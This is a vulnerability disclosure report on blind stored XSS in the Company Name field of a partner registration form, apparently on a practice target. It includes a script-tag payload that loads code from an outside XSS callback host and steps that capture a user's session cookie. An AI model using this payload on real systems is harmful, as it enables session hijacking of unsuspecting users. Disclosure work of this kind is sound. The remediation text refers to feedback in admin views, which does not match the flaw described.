## Title
Blind Stored XSS - Informatica
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://partners.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The **Company Name** field at `https://partners.pwnedbox.site/?view=register` accepts a script payload that executes when the registered user opens their profile at `https://partners.pwnedbox.site/index.php?view=dashboard`. The script sends a callback containing the JavaScript-readable session cookie.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://partners.pwnedbox.site/?view=register`.
2. Fill in the name, email address, and password.
3. Enter the following payload in **Company Name**:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

4. Click **Create Account**, then sign in with the newly registered account.
5. Open the user dashboard and check the XSS reporting dashboard for a callback from `https://partners.pwnedbox.site/index.php?view=dashboard`.
6. Open the callback details to see the captured `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. Registration form containing the payload in the company name field.

<img width="1920" height="967" alt="1" src="https://github.com/user-attachments/assets/6cb251c4-eb6d-4f8a-9dcb-2c29ba308d2e" />

2. Account creation confirmation.

<img width="1920" height="969" alt="2" src="https://github.com/user-attachments/assets/9a5b9eb4-1ba9-4357-84ed-0809d89ed5a5" />

3. User login form.

<img width="1920" height="971" alt="3" src="https://github.com/user-attachments/assets/08580d7d-6050-49ce-8752-c3fbf3144e02" />

4. User dashboard displaying the submitted company name.

<img width="1920" height="973" alt="4" src="https://github.com/user-attachments/assets/8a0d139e-0a71-48b9-a4ce-0944a5a291e7" />

5. XSS reporting dashboard showing a callback from the user dashboard.

<img width="1920" height="967" alt="5" src="https://github.com/user-attachments/assets/23b34509-9e84-49f4-a1b0-cc8ebfa6e662" />

6. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="965" alt="6" src="https://github.com/user-attachments/assets/8aa3a0d9-4f9f-47d7-972c-f1cc4534483b" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
JavaScript executes in the browser session viewing the affected profile and can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to feedback displayed in admin views.
2. Render feedback as text rather than HTML.
3. Set session cookies with HttpOnly, Secure, and an appropriate SameSite attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
